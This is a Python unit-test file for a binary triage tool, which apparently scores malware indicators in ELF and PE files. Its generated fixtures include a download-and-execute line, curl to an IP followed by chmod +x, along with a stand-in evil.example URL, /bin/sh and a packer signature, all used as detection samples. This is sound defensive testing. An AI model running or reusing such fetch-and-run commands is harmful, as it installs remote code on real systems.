"""Tests with generated fixtures (no sample binaries needed)."""
import io
import json
import os
import random
import struct
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from binary_triage import (detect_magic, entropy, extract_strings, parse_elf,
                           parse_pe, render_markdown, triage_file)
from binary_triage.cli import main as cli_main


def make_elf(text=b"\x90" * 64 + b"hello-elf-world\x00") -> bytes:
    shstr = b"\x00.text\x00.shstrtab\x00"
    text_off = 64
    shstr_off = text_off + len(text)
    shoff = shstr_off + len(shstr)
    hdr = bytearray(64)
    hdr[0:4] = b"\x7fELF"
    hdr[4], hdr[5], hdr[6] = 2, 1, 1  # 64-bit, LE, version
    struct.pack_into("<HH", hdr, 16, 2, 62)          # executable, x86-64
    struct.pack_into("<QQQ", hdr, 24, 0x401000, 0, shoff)
    struct.pack_into("<HHHHHH", hdr, 52, 64, 0, 0, 64, 3, 2)

    def sh(name, typ, flags, off, size):
        return struct.pack("<IIQQQQIIQQ", name, typ, flags, 0, off, size, 0, 0, 1, 0)

    return bytes(hdr) + text + shstr + b"".join([
        sh(0, 0, 0, 0, 0),
        sh(1, 1, 0x6, text_off, len(text)),          # .text alloc+exec
        sh(7, 3, 0, shstr_off, len(shstr)),          # .shstrtab
    ])


def make_pe() -> bytes:
    pe_off, opt_size, raw_ptr, vaddr = 0x80, 240, 0x200, 0x1000
    data = bytearray(raw_ptr + 0x200)
    data[0:2] = b"MZ"
    struct.pack_into("<I", data, 0x3C, pe_off)
    data[pe_off:pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", data, pe_off + 4,
                     0x8664, 1, 1700000000, 0, 0, opt_size, 0x0022)
    opt = pe_off + 24
    struct.pack_into("<H", data, opt, 0x20B)         # PE32+
    struct.pack_into("<I", data, opt + 16, 0x1000)   # entry RVA
    struct.pack_into("<H", data, opt + 108, 3)       # subsystem: console
    struct.pack_into("<II", data, opt + 112 + 8, vaddr, 40)  # import dir
    sec = opt + opt_size
    data[sec:sec + 8] = b".text\x00\x00\x00"
    struct.pack_into("<IIII", data, sec + 8, 0x200, vaddr, 0x200, raw_ptr)
    struct.pack_into("<I", data, sec + 36, 0xE0000020)  # code + exec + read + write
    # import descriptor at raw_ptr: OFT, ts, fwd, Name, FT
    struct.pack_into("<IIIII", data, raw_ptr, vaddr + 0x40, 0, 0, vaddr + 0x30, vaddr + 0x40)
    data[raw_ptr + 0x30:raw_ptr + 0x30 + 13] = b"KERNEL32.dll\x00"
    struct.pack_into("<QQQ", data, raw_ptr + 0x40,
                     vaddr + 0x60, (1 << 63) | 42, 0)
    data[raw_ptr + 0x62:raw_ptr + 0x62 + 15] = b"VirtualAllocEx\x00"
    data[raw_ptr + 0x80:raw_ptr + 0x80 + 24] = b"http://evil.example/x\x00\x00\x00"
    return bytes(data)


class TestBasics(unittest.TestCase):
    def test_magic(self):
        self.assertTrue(detect_magic(make_elf()).startswith("ELF"))
        self.assertEqual(detect_magic(make_pe()), "PE executable")
        self.assertEqual(detect_magic(b"MZ" + b"\x00" * 100), "DOS MZ executable")
        self.assertEqual(detect_magic(b"#!/bin/sh\necho hi\n"), "script (shebang)")
        self.assertEqual(detect_magic(b"PK\x03\x04rest"), "ZIP archive")
        self.assertEqual(detect_magic(b"plain text here"), "ASCII/UTF-8 text")

    def test_entropy(self):
        self.assertEqual(entropy(b""), 0.0)
        self.assertEqual(entropy(b"\x00" * 1000), 0.0)
        rng = random.Random(42)
        self.assertGreater(entropy(bytes(rng.randrange(256) for _ in range(8192))), 7.5)

    def test_strings_ascii_and_utf16(self):
        data = b"\x00\x01hello world\x00" + "wide-string".encode("utf-16le") + b"\x00"
        vals = [s["value"] for s in extract_strings(data)]
        self.assertIn("hello world", vals)
        self.assertIn("wide-string", vals)


class TestParsers(unittest.TestCase):
    def test_elf(self):
        info = parse_elf(make_elf())
        self.assertEqual(info["class"], "ELF64")
        self.assertEqual(info["machine"], "x86-64")
        names = [s["name"] for s in info["sections"]]
        self.assertIn(".text", names)
        text = info["sections"][names.index(".text")]
        self.assertTrue(text["executable"])
        self.assertFalse(text["writable"])

    def test_pe_imports(self):
        info = parse_pe(make_pe())
        self.assertEqual(info["format"], "PE32+")
        self.assertEqual(info["machine"], "x86-64")
        self.assertIn("VirtualAllocEx", info["imports"]["KERNEL32.dll"])
        self.assertIn("ordinal_42", info["imports"]["KERNEL32.dll"])
        self.assertTrue(info["sections"][0]["writable"])
        self.assertTrue(info["sections"][0]["executable"])


class TestReport(unittest.TestCase):
    def _triage(self, data: bytes, name="sample.bin"):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / name
            p.write_bytes(data)
            return triage_file(p, include_strings=True), p

    def test_suspicious_text(self):
        payload = (b"curl http://198.51.100.7/payload -o /tmp/x && chmod +x /tmp/x\n"
                   b"contact admin@evil.example UPX! /bin/sh\n")
        r, _ = self._triage(payload)
        ind = r["indicators"]
        self.assertIn("http://198.51.100.7/payload", ind["urls"])
        self.assertIn("198.51.100.7", ind["ip_addresses"])
        self.assertIn("UPX!", ind["packer_signatures"])
        self.assertTrue(ind["shell_command_patterns"])
        self.assertGreater(ind["risk_score"], 0)
        self.assertEqual(len(r["hashes"]["sha256"]), 64)

    def test_pe_report_and_markdown(self):
        r, _ = self._triage(make_pe(), "sample.exe")
        self.assertEqual(r["magic"], "PE executable")
        self.assertIn("VirtualAllocEx", r["indicators"]["suspicious_apis"])
        self.assertIn(".text", r["indicators"]["writable_executable_sections"])
        md = render_markdown(r)
        self.assertIn("# Binary Triage", md)
        self.assertIn("KERNEL32.dll", md)
        json.dumps(r)  # must be JSON-serializable

    def test_cli_json_and_files(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "a.elf"
            p.write_bytes(make_elf())
            out = io.StringIO()
            with redirect_stdout(out):
                rc = cli_main([str(p), "--format", "json",
                               "--json-out", str(Path(d) / "r.json"),
                               "--md-out", str(Path(d) / "r.md")])
            self.assertEqual(rc, 0)
            self.assertEqual(json.loads(out.getvalue())["elf"]["machine"], "x86-64")
            self.assertTrue((Path(d) / "r.json").is_file())
            self.assertIn("Binary Triage", (Path(d) / "r.md").read_text())
            self.assertEqual(cli_main([str(Path(d) / "missing")]), 2)

    @unittest.skipUnless(os.path.exists("/bin/ls"), "no /bin/ls")
    def test_real_system_binary(self):
        r = triage_file("/bin/ls")
        self.assertTrue(r["magic"].startswith("ELF"))
        self.assertTrue(r["elf"]["needed_libraries"] or
                        r["external_tools"].get("readelf_needed_libraries"))


if __name__ == "__main__":
    unittest.main()
